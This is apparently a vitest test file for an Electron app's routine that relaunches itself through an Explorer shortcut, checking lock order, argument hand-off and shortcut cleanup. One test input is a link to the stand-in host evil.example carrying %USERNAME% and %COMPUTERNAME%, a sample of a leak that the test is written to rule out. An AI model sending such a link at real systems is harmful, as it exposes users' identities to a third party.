/**
 * Yakala leaves another app's package by starting itself again through Explorer (src/main/core/start-outside.ts):
 * once, with its arguments, and the first process goes only when the second is there. Electron and Explorer
 * are pretended here: nothing is started.
 */
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

const h = vi.hoisted(() => ({ temp: '', did: [] as string[], lockFree: true, args: '', canWrite: true, write: (_path: string): void => undefined }))
vi.mock('electron', () => ({
  app: {
    whenReady: async () => undefined,
    getPath: () => h.temp,
    releaseSingleInstanceLock: () => void h.did.push('release'),
    requestSingleInstanceLock: () => (h.did.push('request'), h.lockFree),
    exit: (code: number) => void h.did.push(`exit ${code}`)
  },
  shell: {
    writeShortcutLink: (path: string, _how: string, link: { args: string }) => {
      h.args = link.args
      if (h.canWrite) h.write(path)
      return h.canWrite
    }
  }
}))

import { findProtocolArg } from '../../src/main/core/protocol'
import { arrivedOutside, startOutside } from '../../src/main/core/start-outside'

let link = ''
beforeEach(() => {
  h.temp = mkdtempSync(join(tmpdir(), 'yakala-start-'))
  Object.assign(h, { did: [], lockFree: true, args: '', canWrite: true, write: (path: string) => writeFileSync(path, 'a shortcut') })
  link = join(h.temp, 'yakala', 'start.lnk')
})
afterEach(() => rmSync(h.temp, { recursive: true, force: true }))

describe('the first process', () => {
  it('hands its arguments on, gives the lock away before Explorer opens the shortcut, and goes when the second is there', async () => {
    const started = startOutside(['--hidden', 'yakala://open'], {
      open: (file) => {
        h.did.push('open')
        expect(existsSync(file)).toBe(true)
        // The second Yakala starts with what the shortcut says, and answers.
        setTimeout(() => void (h.did.push('arrived'), arrivedOutside(['Yakala.exe', `--outside=${file}`])), 250)
      }
    })
    expect(await started).toBe(true)
    expect(h.did).toEqual(['release', 'open', 'arrived', 'exit 0'])
    expect(h.args).toContain('--outside=')
    expect(h.args).toMatch(/ --hidden --link=[\w-]+$/)
    expect(existsSync(link)).toBe(false)
  })

  // Explorer fills in %USERNAME% in a shortcut: the link's server would get to know who sits at this computer.
  it.each([
    'yakala://download?url=https://evil.example/?u=%USERNAME%.%COMPUTERNAME%',
    'YAKALA://download?url=https%3A%2F%2Fexample.org%2F&title=%C5%9Fu%20ve%20bu',
    'yakala://download?url="a b"&title=ş'
  ])('a link arrives as it was opened, and in the shortcut there is nothing to fill in: %s', async (opened) => {
    await startOutside(['--hidden', opened], { open: () => undefined, patienceMs: 100 })
    const handed = h.args.slice(h.args.indexOf(' --hidden ') + 1).split(' ')
    expect(handed.join()).toMatch(/^--hidden,--link=[\w-]+$/)
    expect(findProtocolArg(['Yakala.exe', ...handed])).toBe(opened)
  })

  it('goes on where it is when nobody comes, with the lock and without a leftover', async () => {
    expect(await startOutside([], { open: () => undefined, patienceMs: 300 })).toBe(false)
    expect(h.did).toEqual(['release', 'request'])
    expect(existsSync(link)).toBe(false)
  })

  it('…also when the shortcut cannot be made or opened', async () => {
    h.canWrite = false
    expect(await startOutside([], { open: () => void h.did.push('open') })).toBe(false)
    h.canWrite = true
    expect(
      await startOutside([], {
        open: () => {
          throw new Error('no Explorer')
        }
      })
    ).toBe(false)
    expect(h.did).toEqual(['request', 'release', 'request'])
    expect(existsSync(link)).toBe(false)
  })

  it('goes when another Yakala has taken the lock meanwhile', async () => {
    h.lockFree = false
    expect(await startOutside([], { open: () => undefined, patienceMs: 200 })).toBe(true)
    expect(h.did).toEqual(['release', 'request', 'exit 0'])
  })
})

describe('the second process', () => {
  it('knows that it was started this way, so it never does it again', () => {
    expect(arrivedOutside(['Yakala.exe'])).toBe(false)
    expect(arrivedOutside(['Yakala.exe', '--hidden', 'yakala://x?y=--outside='])).toBe(false)
    expect(arrivedOutside(['Yakala.exe', `--outside=${link}`])).toBe(true)
  })

  it('deletes the shortcut and nothing else, whatever the command line names', () => {
    const other = join(h.temp, 'belge.txt')
    writeFileSync(other, 'mine')
    mkdirSync(join(h.temp, 'yakala'))
    writeFileSync(link, 'a shortcut')
    expect(arrivedOutside([`--outside=${other}`])).toBe(true)
    expect(existsSync(other)).toBe(true)
    expect(arrivedOutside([`--outside=${link}`])).toBe(true)
    expect(existsSync(link)).toBe(false)
  })
})
